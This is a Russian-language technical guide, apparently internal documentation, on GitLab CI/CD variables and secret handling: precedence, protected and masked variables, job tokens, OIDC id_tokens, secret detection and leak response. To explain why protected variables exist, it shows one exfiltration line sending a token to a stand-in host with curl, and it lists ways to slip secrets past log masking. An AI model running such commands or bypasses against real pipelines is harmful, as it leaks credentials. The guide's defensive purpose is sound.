# Переменные и секреты

Переменные CI/CD — одновременно механизм конфигурации пайплайна и самый частый канал утечки секретов: значение из
настроек проекта доступно любому скрипту джоба, а скрипт пишет тот, кто может запушить ветку. Ниже — откуда берутся
значения и какое побеждает, что на самом деле дают protected и masked, и как заменить долгоживущие токены
короткоживущими. Сверено с документацией GitLab 19.6.

## Приоритет

От высшего к низшему — значение из источника выше перекрывает одноимённые ниже:

1. Переменные политик (pipeline execution и scan execution policies) — только для джобов, добавленных политикой.
2. Переменные ручного джоба (заданные при запуске manual-джоба).
3. Переменные пайплайна: Run pipeline, расписание, API и trigger, push-опция `ci.variable`, переданные из upstream.
4. Переменные проекта.
5. Переменные группы (ближайшая подгруппа побеждает).
6. Переменные инстанса.
7. Переменные из `dotenv`-отчётов джобов, указанных в `needs` или `dependencies`.
8. Переменные из `.gitlab-ci.yml`: `rules:variables`, затем `variables` джоба, затем `workflow:rules:variables`,
   затем глобальные `variables`.
9. Deployment-переменные.
10. Предопределённые переменные (`CI_*`).

Следствия, о которые спотыкаются:

- Переменная из настроек проекта сильнее той же переменной в YAML: `variables: APP_ENV: testing` в джобе не
  подействует, если `APP_ENV` задана в Settings → CI/CD.
- Переменная пайплайна сильнее всего, что хранится в проекте. Тот, кто может запустить пайплайн с переменными,
  может подменить `DEPLOY_HOST` или `KUBE_CONTEXT`. Настройка **Minimum role to use pipeline variables** (с 17.1)
  это ограничивает: на self-managed по умолчанию `maintainer`, вариант `no_one_allowed` запрещает совсем. Для
  параметров запуска лучше подходят `spec:inputs` — они проверяются и в порядок приоритета не входят.
- `dotenv` перекрывает YAML, но не настройки проекта.
- Переменные из `script` (обычный `export`) живут только внутри джоба.

Где переменная раскрывается, зависит от места: в `rules:if`, `environment:name`, `include` значение подставляет
GitLab до запуска, и там недоступны переменные, появляющиеся позже (`dotenv`, переменные раннера); в `script` —
оболочка. Ссылки вида `$OTHER` в значениях UI-переменных раскрываются, только если у переменной включён
«Expand variable reference» (с 18.6 по умолчанию выключен); в YAML то же делает `variables:expand: false`.

## Protected, masked, file

| Свойство | Что делает | Чего не делает |
|---|---|---|
| Protected | переменная попадает только в пайплайны защищённых веток и тегов | не скрывает значение от тех, кто может запускать такие пайплайны |
| Masked | значение заменяется на `[MASKED]` в логе джоба | не мешает отправить секрет наружу или вывести в изменённом виде |
| Masked and hidden | то же, и значение нельзя посмотреть в UI после сохранения | не защищает от чтения в джобе |
| File | значение пишется во временный файл, в переменной — путь | не шифрует файл; он лежит на диске раннера на время джоба |
| Environment scope | переменная действует только для джобов с подходящим `environment` | не заменяет protected: окружение задаётся в YAML |

**Protected.** Это единственная из галочек, которая является границей безопасности, и работает она только вместе
с защитой веток.

- Пайплайн feature-ветки и MR-пайплайн из незащищённой ветки protected-переменные не получают вовсе: переменная
  просто пуста. Типичный симптом — `docker login` или деплой падает с пустым паролем только в MR.
- Причина такого дизайна: `.gitlab-ci.yml` берётся из той же ветки, что и код. Если бы секрет был доступен любой
  ветке, для его кражи хватило бы push'а с `script: - curl -d "$PROD_TOKEN" https://evil.example`. Защищённая
  ветка гарантирует, что код и конфигурация пайплайна прошли через тех, кому разрешён merge.
- MR из форка запускается в проекте форка и не видит переменных родительского проекта. Участник родительского
  проекта может запустить пайплайн форка у себя (Run pipeline на вкладке Pipelines MR) — тогда чужой код получает
  переменные и раннеры проекта; GitLab показывает предупреждение, и сначала нужно прочитать diff.
- С 18.1 есть настройка «Allow merge request pipelines to access protected variables and runners»: доступ даётся,
  только если и source-, и target-ветка защищены, находятся в одном проекте, а у запустившего есть право push
  или merge в target. MR из форков доступа не получают никогда.
- Инстанс можно настроить так, чтобы новые переменные создавались protected по умолчанию.

**Masked.** Требования к значению: одна строка без пробелов, не короче 8 символов; при включённом раскрытии ссылок
из неалфавитных символов разрешены только `_ : @ - + . ~ = /`. Маскирование — поиск точной подстроки в логе:

- `echo "$TOKEN" | base64`, URL-кодирование, вывод по символу, `rev` — всё это маскирование обходит;
- многострочные секреты (приватные ключи, JSON service account) замаскировать нельзя — их хранят как file-переменные
  и не печатают;
- `CI_DEBUG_TRACE` выводит значения в лог; замаскированные заменяются на `[MASKED]`, остальные видны целиком.

С 18.3 видимость по умолчанию для новой переменной — Masked. **Masked and hidden** выбирается только при создании
переменной (существующую перевести нельзя), GA с 17.6 для переменных проекта и группы; для переменных инстанса
опция появилась в 19.0. Обратная сторона: значение нельзя подсмотреть при ротации — его источник должен быть в
хранилище секретов, а не «в GitLab».

**File.** Удобны для kubeconfig, сертификатов, `auth.json` Composer: инструменту передают путь
(`--kubeconfig "$KUBECONFIG_FILE"`). Вне `script` (в `rules:if`, `environment:url`) подставляется содержимое, а не
путь. Переменную типа File нельзя объявить в `.gitlab-ci.yml`.

## CI_JOB_TOKEN

Короткоживущий токен, который GitLab выдаёт каждому джобу; действует, пока джоб выполняется, с правами
пользователя, запустившего пайплайн, но только на ограниченный набор API.

```yaml
publish_package:
  stage: publish
  rules:
    - if: $CI_COMMIT_TAG
  script:
    - >
      curl --fail-with-body
      --header "Job-Token: $CI_JOB_TOKEN"
      --data "tag=$CI_COMMIT_TAG"
      "$CI_API_V4_URL/projects/$CI_PROJECT_ID/packages/composer"

fetch_shared_config:
  stage: .pre
  script:
    - git clone --depth 1 "https://gitlab-ci-token:${CI_JOB_TOKEN}@${CI_SERVER_HOST}/platform/shared-config.git"
```

- Что умеет: container registry и package registry своего проекта, `git clone` по HTTPS (`gitlab-ci-token` как
  логин), запуск downstream-пайплайнов, скачивание артефактов, API releases, environments, deployments,
  Terraform state, secure files.
- **Allowlist.** Доступ к проекту по чужому job token разрешён только проектам и группам из списка «CI/CD job
  token allowlist» (Settings → CI/CD → Job token permissions) этого проекта. С GitLab 18.0 ограничение включено
  по умолчанию для всех проектов; администратор self-managed может сделать его неотключаемым (с 17.6). Симптом —
  `403` или `Failed to pull image` при обращении к образу, пакету или репозиторию соседнего проекта: проект-потребитель
  нужно добавить в allowlist проекта-источника. Группа в списке покрывает все свои проекты и подгруппы.
- **Fine-grained permissions** (GA с 18.3): для каждой записи allowlist выбирают конкретные разрешения — например,
  только чтение пакетов.
- Пуш в репозиторий по job token выключен по умолчанию и включается настройкой проекта (GA с 18.4).
- Токен действует с правами запустившего: пайплайн по расписанию работает от имени владельца расписания, и его
  уход из проекта ломает доступы.

Job token закрывает большинство задач, для которых раньше заводили personal access token в переменных: установка
приватных Composer-пакетов из package registry, доступ к образам соседних проектов, вызов API своего проекта.

## id_tokens: OIDC вместо долгоживущих секретов

`id_tokens` просит GitLab выпустить для джоба JWT, подписанный ключом инстанса (RS256). Внешняя система (Vault, AWS,
GCP, Azure) проверяет подпись по JWKS GitLab и по claims решает, выдать ли временные учётные данные. В GitLab при
этом не хранится ничего, что можно украсть и использовать позже.

```yaml
deploy_production:
  stage: deploy
  environment:
    name: production
  id_tokens:
    VAULT_ID_TOKEN:
      aud: https://vault.example.com
    AWS_ID_TOKEN:
      aud: sts.amazonaws.com
  secrets:
    DATABASE_PASSWORD:
      vault: shop/api/production/db/password@secrets
      token: $VAULT_ID_TOKEN
      file: false
  variables:
    VAULT_SERVER_URL: https://vault.example.com
    VAULT_AUTH_ROLE: shop-api-production
    AWS_ROLE_ARN: arn:aws:iam::123456789012:role/gitlab-shop-api-deploy
  script:
    - >
      aws sts assume-role-with-web-identity
      --role-arn "$AWS_ROLE_ARN"
      --role-session-name "gitlab-$CI_JOB_ID"
      --web-identity-token "$AWS_ID_TOKEN"
      --duration-seconds 900 > sts.json
    - ./ci/deploy.sh production
```

- `aud` обязателен; разные аудитории для разных систем не дают одной системе использовать токен против другой.
- Срок жизни токена — таймаут джоба (или 5 минут, если таймаут не задан).
- Claims, по которым строят политику доверия: `project_path`, `namespace_path`, `ref`, `ref_type`, `ref_protected`,
  `environment`, `environment_protected`, `deployment_tier` (в `sub` с 18.7), `pipeline_source`, `user_login`,
  `runner_environment`. `sub` по умолчанию — `project_path:{group}/{project}:ref_type:{type}:ref:{branch}`.
- Роль в Vault или trust policy в AWS должна проверять не только проект, но и `ref_protected: true` и окружение.
  Привязка только к `project_path` означает, что секрет получит джоб из любой ветки.
- `id_tokens` доступны на Free. Ключ `secrets` (нативное чтение из Vault, GCP Secret Manager, Azure Key Vault, с
  19.0 — GitLab Secrets Manager) — Premium; на Free то же делается вручную: `vault write auth/jwt/login`
  с ID-токеном в `script`.
- `CI_JOB_JWT`, `CI_JOB_JWT_V1` и `CI_JOB_JWT_V2` удалены в GitLab 17.0. Они выдавались каждому джобу без запроса и
  с фиксированной аудиторией; старые интеграции с Vault после обновления получают `401` — нужен переход на
  `id_tokens`, а в Vault `bound_issuer` должен включать `https://`.
- По умолчанию `secrets` кладёт значение в файл и даёт путь; `file: false` — значение в переменную.

Устройство Vault, движки и политики — на странице
[Vault](../../../../infrastructure/secrets-management/vault/index.md); общие принципы — в
[управлении секретами](../../../../infrastructure/secrets-management/index.md).

## Обнаружение секретов

- **Secret push protection** (Ultimate, GA с 17.5) — проверка в pre-receive: push с распознанным секретом
  отклоняется. Проверяются только изменения, файлы до 1 МиБ и высокоточные шаблоны. Обход —
  `git push -o secret_push_protection.skip_all` или `[skip secret push protection]` в сообщении коммита, пишется в
  аудит.
- **Pipeline secret detection** — джоб из шаблона `Jobs/Secret-Detection.gitlab-ci.yml` (на базе Gitleaks),
  доступен на Free; находки в виджете MR и дашборд уязвимостей — Ultimate. Срабатывает после push'а: секрет уже в
  истории и подлежит ротации.
- На Free и Premium push protection заменяют pre-commit хуком и server-side хуком с gitleaks. Инструменты и
  процесс разбора находок — в [secret scanning](../../../../security/secret-scanning/index.md).

Найденный секрет считается скомпрометированным независимо от того, успели ли его удалить из ветки: порядок
действий — отозвать, выпустить новый, потом чистить историю
(см. [ротацию](../../../../infrastructure/secrets-management/rotation/index.md)).

### Процедура при утечке

1. **Отозвать — сразу.** Токен GitLab отзывают в настройках или через API, ключ облака деактивируют, пароль БД
   меняют. Если мгновенный отзыв уронит production, сначала выпускают второй секрет, переключают сервис и отзывают
   старый — счёт идёт на минуты, не на дни.
2. **Определить окно.** Когда секрет попал в репозиторий и где он успел оказаться:

   ```bash
   git log --all -S"$LEAKED_VALUE" --format='%h %an %ad %s'
   ```

   Помимо истории это логи джобов, артефакты, диффы и комментарии MR, форки, зеркала, экспорт проекта, бэкапы,
   локальные клоны. Публичный репозиторий или лог публичного пайплайна — считать, что секрет прочитан.
3. **Проверить логи использования за окно.** У токенов GitLab — `last_used_at` и audit events; у облака — журнал
   вызовов API (CloudTrail и аналоги); у PostgreSQL — `log_connections`; у Vault — audit device. Ищут обращения
   с незнакомых адресов и нетипичные действия. Нашли — это уже инцидент безопасности со своим процессом, а не
   ротация.
4. **Выпустить новый секрет** с минимальными правами и сроком жизни, положить в переменную (protected, masked) или
   внешнее хранилище, перевыкатить потребителей, убедиться, что старый нигде не используется: после отзыва ошибок
   аутентификации быть не должно.
5. **Вычистить историю** — последним шагом и не всегда. Варианты:
   - GitLab: Settings → Repository → Repository maintenance → **Redact text** (замена точных строк на
     `***REMOVED***`) или **Remove blobs**; нужна роль Owner, GA с 17.9. Затем Run housekeeping и через 30 минут
     Prune unreachable objects.
   - Локально, в свежем клоне:

   ```bash
   git filter-repo --replace-text replacements.txt
   git filter-repo --invert-paths --path config/secrets.php
   git push origin --force --all
   git push origin --force --tags
   ```

   Строка `replacements.txt` имеет вид `значение==>***REMOVED***`. `filter-repo` удаляет remote `origin` — его
   добавляют заново; на время force push с защищённых веток снимают запрет. Файл `filter-repo/commit-map` загружают
   в Repository maintenance → Start cleanup, чтобы GitLab убрал старые объекты.
6. **Разобрать причину**: почему секрет оказался в коде и почему его не остановила проверка; включить push protection
   или pre-commit хук, заменить долгоживущий секрет на `id_tokens`.

Почему чистка истории не заменяет отзыв:

- Переписывание меняет SHA всех последующих коммитов, но не трогает копии: клоны и форки у людей, логи и
  артефакты джобов, диффы MR, бэкапы, поисковый индекс. Старые объекты остаются на сервере до housekeeping и prune.
- Автоматические сканеры находят секреты в публичных репозиториях за минуты — раньше, чем завершится чистка.
- Цена переписывания высока: всем нужен новый клон, открытые MR требуют rebase, пайплайны и ссылки на старые SHA
  ломаются, подписи коммитов теряются. Для отозванного секрета она часто не оправдана: мёртвый токен в истории
  безвреден. Чистят, когда в истории остались данные, которые нельзя «отозвать»: персональные данные, внутренние
  адреса, приватные ключи с долгой жизнью у третьих сторон.

## Типичные ошибки

| Симптом | Причина | Что делать |
|---|---|---|
| переменная пуста в MR-пайплайне | она protected, ветка — нет | не использовать секрет в MR или защищать ветки и включить доступ MR-пайплайнов |
| значение из YAML «не применяется» | одноимённая переменная в настройках проекта или группы | проверить приоритет, переименовать |
| секрет виден в логе | вывод в изменённом виде, `set -x`, `CI_DEBUG_TRACE` | не печатать; удалить лог джоба, ротировать |
| `Unable to mask variable` при сохранении | пробелы, перенос строки, недопустимые символы | file-переменная или внешнее хранилище |
| `403` при доступе к соседнему проекту по `CI_JOB_TOKEN` | проекта нет в allowlist | добавить проект или группу в allowlist источника |
| Vault отвечает `401` после обновления GitLab | использовался `CI_JOB_JWT` | перейти на `id_tokens` |
| пайплайн по расписанию потерял доступы | владелец расписания ушёл из проекта | передать расписание, использовать сервисный аккаунт |
| секрет «protected», но попал в сборку ветки | ветка защищена шаблоном шире, чем задумано | пересмотреть шаблоны protected branches |

## Чек-лист

- Продакшен-секреты — protected и, где возможно, с environment scope; ветки и теги релизов защищены.
- В переменных нет personal access tokens там, где хватает `CI_JOB_TOKEN`; allowlist содержит только нужные проекты.
- Доступ к Vault и облакам — через `id_tokens`; политики доверия проверяют `ref_protected` и окружение.
- Роль, которой разрешены переменные пайплайна, ограничена; параметры запуска переведены на inputs.
- Privileged- и продакшен-раннеры — protected (см. [раннеры](../runners-and-image-builds/index.md)).
- `CI_DEBUG_TRACE` не включён постоянно; логи с отладкой удаляются.
- Утёкший секрет ротируется, а не «удаляется из лога».

## Источники

- [GitLab CI/CD variables](https://docs.gitlab.com/ci/variables/)
- [Predefined CI/CD variables reference](https://docs.gitlab.com/ci/variables/predefined_variables/)
- [CI/CD job token](https://docs.gitlab.com/ci/jobs/ci_job_token/) и
  [Fine-grained permissions for CI/CD job tokens](https://docs.gitlab.com/ci/jobs/fine_grained_permissions/)
- [OpenID Connect (OIDC) authentication using ID tokens](https://docs.gitlab.com/ci/secrets/id_token_authentication/)
- [Using external secrets in CI](https://docs.gitlab.com/ci/secrets/)
- [Connect to cloud services](https://docs.gitlab.com/ci/cloud_services/)
- [Merge request pipelines: access to protected variables and runners](https://docs.gitlab.com/ci/pipelines/merge_request_pipelines/)
- [Secret push protection](https://docs.gitlab.com/user/application_security/secret_detection/secret_push_protection/)
- [Repository size: remove blobs, redact text](https://docs.gitlab.com/user/project/repository/repository_size/)
- [git-filter-repo](https://github.com/newren/git-filter-repo)
- [Deprecations and removals by version](https://docs.gitlab.com/update/deprecations/)
